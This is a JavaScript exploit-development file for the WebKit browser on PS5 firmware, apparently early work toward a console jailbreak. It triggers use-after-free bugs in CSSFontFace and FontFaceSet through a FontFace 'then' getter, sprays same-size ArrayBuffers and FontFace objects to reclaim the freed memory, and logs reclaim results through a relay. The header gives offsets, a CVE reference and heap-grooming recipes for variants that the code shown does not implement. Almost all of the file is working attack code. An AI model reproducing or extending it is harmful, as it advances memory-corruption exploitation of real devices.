/* 14.05 WebKit probe v2: real engine fingerprint + CSSFontFace UAF tests.
 *
 * Variant A: upstream regression trigger for WebKit bug 312202
 *   (FontFaceSet::load UAF; fix db05eacaeb0c, PS5 14.20+ patched).
 *   LayoutTests/fast/text/fontface-setstatus-crash.html recipe:
 *     CSS @font-face family x src local(Arial) unicode-range U+0042
 *     JS FontFace x local(Helvetica) unicode-range U+0041, void A.loaded()
 *     FontFace.prototype.then getter removes the rule + forces style recalc
 *     document.fonts.load('1em x', 'AB')
 *   CRITICAL: never iterate document.fonts before the trigger. Wrapping a
 *   CSS-connected face in a JS FontFace holds a strong Ref<CSSFontFace> and
 *   prevents the free (this is why v1 reported CLEAN).
 *   After free: spray 2000 x ArrayBuffer(192) filled like galberik
 *   (maxOp=512 at +100, status=Success(3) at +130, id at +168).
 *   If vulnerable, native continues with the dangling CSSFontFace:
 *   wrapper() writes WeakPtr m_wrapper (+104) and clients table (+88).
 *
 * Variant B: same trigger plus galberik 14.00/14.10 heap groom
 *   (1700 canvas 2D contexts with DASH line dash, 8 controls, 3 FontFaceSets,
 *    post-carrier 1700 strings + save/lineWidth=2) in case reclaim geometry
 *   needs the PS5 layout.
 *
 * Variant C: CSSFontFace iterateClients UAF (CVE-2026-43715, WK-1400,
 *   PS5 14.20 unpatched per Khal0da research, V974B recipe):
 *   CSS face via document.fonts.values(), eager FACE.loaded, FACE.load();
 *   getter does RULE.style.setProperty('font-weight','bold') + layout (adopt
 *   frees the old CSSFontFace), then zeroed 192B ArrayBuffer wave; after
 *   iterateClients returns m_status=Success(3) writeback at +130.
 *
 * Every variant flushes the relay before and after the trigger.
 */
(function () {
  "use strict";

  var CARRIER_SIZE = 192;
  var MAX_OP_OFFSET = 100;
  var STATUS_OFFSET = 130;
  var ID_OFFSET = 168;
  var TABLE_OFFSET = 88;
  var WRAPPER_OFFSET = 104;
  var OP_COUNT_OFFSET = 96;
  var GROOM_PAIRS = 1700;

  var BIT_BUFFER = new ArrayBuffer(8);
  var BIT_U32 = new Uint32Array(BIT_BUFFER);
  var BIT_F64 = new Float64Array(BIT_BUFFER);

  function float64_from_bits(lo, hi) {
    BIT_U32[0] = lo >>> 0;
    BIT_U32[1] = hi >>> 0;
    return BIT_F64[0];
  }
  function put32(v, off, x) {
    v[off] = x & 255;
    v[off + 1] = (x >>> 8) & 255;
    v[off + 2] = (x >>> 16) & 255;
    v[off + 3] = (x >>> 24) & 255;
  }
  function read32(v, off) {
    return (v[off] | (v[off + 1] << 8) | (v[off + 2] << 16) | (v[off + 3] << 24)) >>> 0;
  }
  function qword(v, off) {
    var x = 0n;
    for (var i = 7; i >= 0; i--) x = (x << 8n) | BigInt(v[off + i]);
    return x;
  }
  function hex64(x) {
    return "0x" + x.toString(16).padStart(16, "0");
  }
  function errStr(e) {
    if (!e) return "none";
    var n = e.name ? String(e.name) : "Error";
    var m = e.message ? String(e.message) : String(e);
    return (n + ":" + m).slice(0, 160);
  }
  function hasFn(obj, name) {
    try { return typeof obj[name] === "function"; } catch (e) { return false; }
  }
  function hasProp(obj, name) {
    try { return typeof obj[name] !== "undefined"; } catch (e) { return false; }
  }

  function feats() {
    var out = [];
    function add(k, v) { out.push(k + "=" + (v ? 1 : 0)); }
    function def(k, fn) { var v = false; try { v = !!fn(); } catch (e) { v = false; } add(k, v); }
    def("groupBy", function () { return typeof Object.groupBy === "function"; });
    def("mapGroupBy", function () { return typeof Map.groupBy === "function"; });
    def("withResolvers", function () { return hasFn(Promise, "withResolvers"); });
    def("promiseTry", function () { return typeof Promise.try === "function"; });
    def("fromAsync", function () { return hasFn(Array, "fromAsync"); });
    def("iteratorHelpers", function () { return typeof Iterator === "function" && !!Iterator.prototype && hasFn(Iterator.prototype, "map"); });
    def("setUnion", function () { return hasFn(Set.prototype, "union"); });
    def("setDiff", function () { return hasFn(Set.prototype, "difference"); });
    def("setInter", function () { return hasFn(Set.prototype, "intersection"); });
    def("setIsSub", function () { return hasFn(Set.prototype, "isSubsetOf"); });
    def("setSymDiff", function () { return hasFn(Set.prototype, "symmetricDifference"); });
    def("abTransfer", function () { return hasFn(ArrayBuffer.prototype, "transfer"); });
    def("abTransferToFixed", function () { return hasFn(ArrayBuffer.prototype, "transferToFixedLength"); });
    def("abResize", function () { return hasFn(ArrayBuffer.prototype, "resize"); });
    def("isWellFormed", function () { return hasFn(String.prototype, "isWellFormed"); });
    def("toWellFormed", function () { return hasFn(String.prototype, "toWellFormed"); });
    def("reEscaper", function () { return typeof RegExp.escape === "function"; });
    def("reVFlag", function () { new RegExp("", "v"); return true; });
    def("reDupNamed", function () { new RegExp("(?<a>x)|(?<a>y)"); return true; });
    def("urlParse", function () { return typeof URL.parse === "function"; });
    def("urlCanParse", function () { return hasFn(URL, "canParse"); });
    def("f16", function () { return typeof Float16Array === "function"; });
    def("sumPrecise", function () { return typeof Math.sumPrecise === "function"; });
    def("errIsError", function () { return typeof Error.isError === "function"; });
    def("fromBase64", function () { return hasFn(Uint8Array, "fromBase64"); });
    def("fromHex", function () { return hasFn(Uint8Array, "fromHex"); });
    def("durFmt", function () { return typeof Intl.DurationFormat === "function"; });
    def("temporal", function () { return typeof Temporal === "object" && Temporal !== null; });
    def("structClone", function () { return typeof structuredClone === "function"; });
    def("weakRef", function () { return typeof WeakRef === "function"; });
    def("finReg", function () { return typeof FinalizationRegistry === "function"; });
    def("bigint", function () { return typeof BigInt === "function"; });
    def("sab", function () { return typeof SharedArrayBuffer === "function"; });
    def("wasm", function () { return typeof WebAssembly === "object" && WebAssembly !== null; });
    def("wasmStreaming", function () { return typeof WebAssembly === "object" && hasFn(WebAssembly, "instantiateStreaming"); });
    def("wasmMemory64", function () { return typeof WebAssembly === "object" && !!WebAssembly.Memory && /64/.test(String(WebAssembly.Memory)); });
    def("offscreen", function () { return typeof OffscreenCanvas === "function"; });
    def("webgl2", function () { var c = document.createElement("canvas"); return !!c.getContext("webgl2"); });
    def("webgl1", function () { var c = document.createElement("canvas"); return !!c.getContext("webgl"); });
    def("webgpu", function () { return !!(navigator.gpu); });
    def("audio", function () { return typeof AudioContext === "function" || typeof webkitAudioContext === "function"; });
    def("idb", function () { return typeof indexedDB !== "undefined"; });
    def("sw", function () { return !!(navigator.serviceWorker); });
    def("worker", function () { return typeof Worker === "function"; });
    def("msgch", function () { return typeof MessageChannel === "function"; });
    def("uuid", function () { return !!(crypto && hasFn(crypto, "randomUUID")); });
    def("segmenter", function () { return typeof Intl.Segmenter === "function"; });
    def("toSorted", function () { return hasFn(Array.prototype, "toSorted"); });
    def("toReversed", function () { return hasFn(Array.prototype, "toReversed"); });
    def("findLast", function () { return hasFn(Array.prototype, "findLast"); });
    def("objHasOwn", function () { return hasFn(Object, "hasOwn"); });
    def("arrayAt", function () { return hasFn(Array.prototype, "at"); });
    def("fontFace", function () { return typeof FontFace === "function"; });
    def("fontFaceSet", function () { return typeof FontFaceSet === "function"; });
    def("fontsLoad", function () { return !!(document.fonts && hasFn(document.fonts, "load")); });
    def("fontsCheck", function () { return !!(document.fonts && hasFn(document.fonts, "check")); });
    def("fontsValues", function () { return !!(document.fonts && hasFn(document.fonts, "values")); });
    def("sendBeacon", function () { return hasFn(navigator, "sendBeacon"); });
    def("fetch", function () { return typeof fetch === "function"; });
    def("resObs", function () { return typeof ResizeObserver === "function"; });
    def("abortAny", function () { return hasFn(AbortSignal, "any"); });
    def("abortTimeout", function () { return hasFn(AbortSignal, "timeout"); });
    def("streams", function () { return typeof ReadableStream === "function"; });
    def("compression", function () { return typeof CompressionStream === "function"; });
    def("dialog", function () { return typeof HTMLDialogElement === "function"; });
    def("popover", function () { return typeof HTMLElement !== "undefined" && hasFn(HTMLElement.prototype, "showPopover"); });
    def("viewTrans", function () { return !!document.startViewTransition; });
    def("cssHas", function () { return !!(window.CSS && hasFn(CSS, "supports") && CSS.supports("selector(:has(*))")); });
    def("cssNesting", function () { return !!(window.CSS && hasFn(CSS, "supports") && CSS.supports("& div { color: red; }")); });
    return out.join(" ");
  }

  function runProbe(mark) {
    function log(tag, detail) {
      try { mark(tag, detail == null ? "" : String(detail)); } catch (e) {}
    }
    function flush() {
      try { if (window.PHLog && window.PHLog.flushRelay) window.PHLog.flushRelay(); } catch (e) {}
    }

    window.__fontProbeKeep = window.__fontProbeKeep || [];

    // ---- Fingerprint (all checks real) ----
    var ua = "";
    try { ua = navigator.userAgent || "unknown"; } catch (e) {}
    log("FP-UA", ua + " | app=" + (navigator.appVersion || "?") + " | plat=" + (navigator.platform || "?"));
    log("FP-FEAT", feats());
    try {
      var ffp = [], fsp = [];
      for (var pk in FontFace.prototype) ffp.push(pk);
      for (var pk2 in FontFaceSet.prototype) fsp.push(pk2);
      log("FP-PROTO", "FF=" + ffp.join(",") + " | FFS=" + fsp.join(","));
    } catch (eProto) {
      log("FP-PROTO", "ERR " + errStr(eProto));
    }
    flush();

    if (typeof FontFace === "undefined" || !document.fonts || typeof document.fonts.load !== "function") {
      log("FONT2-ENV", "missing FontFace/document.fonts.load");
      flush();
      return Promise.resolve(false);
    }

    /* ---------- v3 helpers ---------- */
    var thenInstalled = false;
    function installThen(getter) {
      try {
        Object.defineProperty(FontFace.prototype, "then", { configurable: true, get: getter, set: function () {} });
        thenInstalled = true;
        return true;
      } catch (e) { return false; }
    }
    function uninstallThen() {
      if (!thenInstalled) return;
      thenInstalled = false;
      try { delete FontFace.prototype.then; } catch (e) {}
    }
    function safeStr(fn, dflt) {
      try {
        var v = fn();
        return (v === undefined || v === null) ? String(dflt) : String(v);
      } catch (e) { return "ERR:" + errStr(e); }
    }

    /* ---------- D: same-size FontFace reclaim oracle ----------
     * Upstream bug 312202 trigger with src:url(nonexistent-font.woff) for the
     * CSS face. In the .then getter: deleteRule(0) + force layout frees the
     * CSS CSSFontFace. Then allocate new FontFace objects: each owns a fresh
     * 192-byte CSSFontFace from the same fastMalloc class, so the first one
     * should land in the freed slot if the UAF is live.
     * Readout: faces returned by document.fonts.load()
     *   - includes one of our Y faces, or promise hangs on Y -> UAF live
     *   - [CSS wrapper, A] resolves fast, Y untouched     -> not freed / patched
     */
    function runReclaimOracle(tag) {
      return new Promise(function (resolveV) {
        var t0 = Date.now();
        var fam = "rq" + Math.random().toString(36).slice(2, 7) + tag;
        var yNames = [];
        for (var yi = 0; yi < 64; yi++) yNames.push("y" + yi + fam);
        var styleEl = null, A = null;
        var fired = 0, done = false, resolved = false, hit = -1;
        var ys = [];
        var keep = { tag: tag, style: null, A: null, ys: ys };
        var timers = [];

        function yStates() {
          var st = [];
          for (var i = 0; i < ys.length && i < 10; i++) st.push(safeStr(function () { return ys[i].status; }, "?"));
          return st.join(",");
        }
        function finish(reason, positive) {
          if (done) return;
          done = true;
          for (var i = 0; i < timers.length; i++) { try { clearTimeout(timers[i]); } catch (e) {} }
          uninstallThen();
          try { if (styleEl && styleEl.parentNode) styleEl.parentNode.removeChild(styleEl); } catch (e1) {}
          try { if (A) document.fonts.delete(A); } catch (e2) {}
          keep.style = styleEl; keep.A = A;
          window.__fontProbeKeep.push(keep);
          log("FONT3-D-DONE", "v=" + tag + " reason=" + reason + " positive=" + (positive ? 1 : 0) + " ms=" + (Date.now() - t0));
          flush();
          resolveV(positive);
        }

        try {
          styleEl = document.createElement("style");
          styleEl.id = "fp3d_" + tag;
          styleEl.textContent = "@font-face{font-family:" + fam + ";src:url(nonexistent-font.woff);unicode-range:U+0042;}";
          document.head.appendChild(styleEl);
          void document.body.offsetTop;
          A = new FontFace(fam, "local(Helvetica)", { unicodeRange: "U+0041" });
          document.fonts.add(A);
          void A.loaded;
          keep.style = styleEl; keep.A = A;
          log("FONT3-D-SETUP", "v=" + tag + " fam=" + fam + " status=" + safeStr(function () { return A.status; }, "?"));
          flush();
        } catch (eS) {
          log("FONT3-D-SETUP-ERR", "v=" + tag + " " + errStr(eS));
          flush();
          resolveV(false);
          return;
        }

        var okDef = installThen(function () {
          fired++;
          var self = this;
          var info = safeStr(function () { return self.family; }, "?") + "/" + safeStr(function () { return self.status; }, "?");
          if (fired === 1 && self === A) {
            try {
              styleEl.sheet.deleteRule(0);
              void document.body.offsetTop;
              void document.body.offsetHeight;
              void document.documentElement.offsetHeight;
            } catch (eF) {}
            for (var i = 0; i < yNames.length; i++) {
              try { ys.push(new FontFace(yNames[i], "local(Helvetica)", { unicodeRange: "U+0041" })); } catch (eY) {}
            }
            log("FONT3-D-GETTER", "fire=1 this=" + info + " ys=" + ys.length + " rulesLeft=" + safeStr(function () { return styleEl.sheet.cssRules.length; }, "?") + " ms=" + (Date.now() - t0));
            flush();
            return undefined;
          }
          if (fired <= 6) log("FONT3-D-GETTER-EXTRA", "fire=" + fired + " this=" + info);
          return undefined;
        });
        if (!okDef) {
          log("FONT3-D-DEFINE-ERR", "v=" + tag);
          flush();
          resolveV(false);
          return;
        }

        var p = null;
        try {
          p = document.fonts.load("1em " + fam, "AB");
          log("FONT3-D-LOAD-CALLED", "v=" + tag + " firedAfterCall=" + fired + " promise=" + (p && typeof p.then));
          flush();
        } catch (eL) {
          log("FONT3-D-LOAD-THREW", "v=" + tag + " " + errStr(eL));
          flush();
        }
        if (p && typeof p.then === "function") {
          try {
            p.then(function (faces) {
              resolved = true;
              var names = [];
              var n = faces ? faces.length : 0;
              for (var i = 0; i < n; i++) {
                var f = faces[i];
                names.push(safeStr(function () { return f.family; }, "?") + ":" + safeStr(function () { return f.status; }, "?"));
                for (var j = 0; j < ys.length; j++) if (f === ys[j] && hit < 0) hit = j;
              }
              log("FONT3-D-RESOLVED", "v=" + tag + " faces=" + n + " names=" + names.join(",") + " reclaimY=" + hit + " fired=" + fired + " ms=" + (Date.now() - t0));
              log("FONT3-D-YSTATUS", "v=" + tag + " y=" + yStates());
              flush();
              finish("resolved", hit >= 0);
            }, function (err) {
              log("FONT3-D-REJECTED", "v=" + tag + " err=" + errStr(err) + " fired=" + fired + " ms=" + (Date.now() - t0));
              flush();
              finish("rejected", false);
            });
          } catch (eT) {
            log("FONT3-D-THEN-ERR", "v=" + tag + " " + errStr(eT));
          }
        }
        timers.push(setTimeout(function () {
          if (done) return;
          if (!resolved) {
            log("FONT3-D-HANG", "v=" + tag + " resolved=0 fired=" + fired + " ms=" + (Date.now() - t0));
            log("FONT3-D-HANG-Y", "v=" + tag + " y=" + yStates());
            flush();
            finish("hang", true);
          }
        }, 1300));
      });
    }

    /* ---------- E: zeroed ArrayBuffer size sweep ---------- */
    function runSweepOne(tag, size, count) {
      return new Promise(function (resolveV) {
        var t0 = Date.now();
        var fam = "sw" + Math.random().toString(36).slice(2, 7) + tag;
        var styleEl = null, A = null;
        var fired = 0, done = false, mutated = false, resolved = false;
        var carriers = [];
        var timers = [];

        function scan(phase, verbose) {
          if (mutated) return true;
          var changedCarriers = 0, totalNZ = 0, detail = [];
          for (var i = 0; i < carriers.length; i++) {
            var v = carriers[i];
            var nz = 0, first = -1;
            for (var o = 0; o < size; o++) {
              if (v[o] !== 0) {
                nz++;
                if (first < 0) first = o;
                if (detail.length < 16) detail.push("i" + i + "@" + o + "=" + v[o].toString(16));
              }
            }
            if (nz > 0) {
              changedCarriers++;
              totalNZ += nz;
              if (detail.length < 26) {
                var qs = [];
                for (var qo = 0; qo + 8 <= size && qo < 192; qo += 8) {
                  var q = 0n;
                  for (var k = 7; k >= 0; k--) q = (q << 8n) | BigInt(v[qo + k]);
                  if (q !== 0n) qs.push(qo + ":0x" + q.toString(16));
                }
                detail.push("i" + i + "Q[" + qs.slice(0, 12).join(",") + "]");
              }
            }
          }
          if (changedCarriers > 0) {
            mutated = true;
            log("FONT3-E-MUTATION", "v=" + tag + " size=" + size + " phase=" + phase + " carriers=" + carriers.length + " changed=" + changedCarriers + " nz=" + totalNZ + " fired=" + fired + " ms=" + (Date.now() - t0) + " | " + detail.join(" ; "));
            flush();
            return true;
          }
          if (verbose) {
            log("FONT3-E-CLEAN", "v=" + tag + " size=" + size + " phase=" + phase + " carriers=" + carriers.length + " fired=" + fired + " resolved=" + (resolved ? 1 : 0) + " ms=" + (Date.now() - t0));
            flush();
          }
          return false;
        }

        function finish(reason, positive) {
          if (done) return;
          done = true;
          for (var i = 0; i < timers.length; i++) { try { clearTimeout(timers[i]); } catch (e) {} }
          uninstallThen();
          try { if (styleEl && styleEl.parentNode) styleEl.parentNode.removeChild(styleEl); } catch (e1) {}
          try { if (A) document.fonts.delete(A); } catch (e2) {}
          window.__fontProbeKeep.push({ tag: tag, size: size, carriers: carriers, style: styleEl, A: A });
          resolveV(positive);
        }

        function finishMutatedOnTimer() {
          // give sendBeacon time to leave before touching anything else
          timers.push(setTimeout(function () { finish("mutation", true); }, 120));
        }

        try {
          styleEl = document.createElement("style");
          styleEl.id = "fp3e_" + tag;
          styleEl.textContent = "@font-face{font-family:" + fam + ";src:url(nonexistent-font.woff);unicode-range:U+0042;}";
          document.head.appendChild(styleEl);
          void document.body.offsetTop;
          A = new FontFace(fam, "local(Helvetica)", { unicodeRange: "U+0041" });
          document.fonts.add(A);
          void A.loaded;
        } catch (eS) {
          log("FONT3-E-SETUP-ERR", "v=" + tag + " size=" + size + " " + errStr(eS));
          flush();
          resolveV(false);
          return;
        }

        var okDef = installThen(function () {
          fired++;
          if (fired === 1 && this === A) {
            try {
              styleEl.sheet.deleteRule(0);
              void document.body.offsetTop;
              void document.body.offsetHeight;
              void document.documentElement.offsetHeight;
            } catch (eF) {}
            for (var i = 0; i < count; i++) {
              try {
                var ab = new ArrayBuffer(size);
                var v = new Uint8Array(ab);
                v.fill(0);
                carriers.push(v);
              } catch (eA) { break; }
            }
            log("FONT3-E-GETTER", "v=" + tag + " size=" + size + " carriers=" + carriers.length + " ms=" + (Date.now() - t0));
            flush();
            return undefined;
          }
          return undefined;
        });
        if (!okDef) {
          log("FONT3-E-DEFINE-ERR", "v=" + tag + " size=" + size);
          flush();
          resolveV(false);
          return;
        }

        var p = null;
        try {
          p = document.fonts.load("1em " + fam, "AB");
        } catch (eL) {
          log("FONT3-E-LOAD-THREW", "v=" + tag + " size=" + size + " " + errStr(eL));
        }
        if (scan("sync", false)) { finishMutatedOnTimer(); return; }
        if (p && typeof p.then === "function") {
          try {
            p.then(function () {
              resolved = true;
              if (!mutated && !done) { if (scan("resolve", false)) finishMutatedOnTimer(); }
            }, function (err) {
              resolved = true;
              if (!mutated && !done) log("FONT3-E-REJECTED", "v=" + tag + " size=" + size + " err=" + errStr(err));
            });
          } catch (eT) {}
        }
        timers.push(setTimeout(function () { if (!done && !mutated) { if (scan("t60", false)) finishMutatedOnTimer(); } }, 60));
        timers.push(setTimeout(function () {
          if (done) return;
          if (!mutated) scan("t220", true);
          if (mutated) finishMutatedOnTimer();
          else finish("clean", false);
        }, 220));
      });
    }

    function runSweep(tag, sizes, count) {
      return (async function () {
        for (var si = 0; si < sizes.length; si++) {
          var size = sizes[si];
          var r = await runSweepOne(tag + "x" + size, size, count);
          if (r) return true;
        }
        return false;
      })();
    }

    // ---- v3 run order ----
    return (async function () {
      log("FONT3-BEGIN", "D=reclaim-oracle E=size-sweep");
      flush();
      var d = await runReclaimOracle("D");
      if (d) return true;
      var e = await runSweep("E", [112, 128, 144, 160, 176, 192, 208, 224, 240, 256, 288, 320, 352, 384, 416, 448, 480, 512, 576, 640], 1500);
      log("FONT3-END", "result=" + (e ? "mutation" : "clean"));
      flush();
      return e;
    })();

  }

  window.__runFontProbe = runProbe;
})();
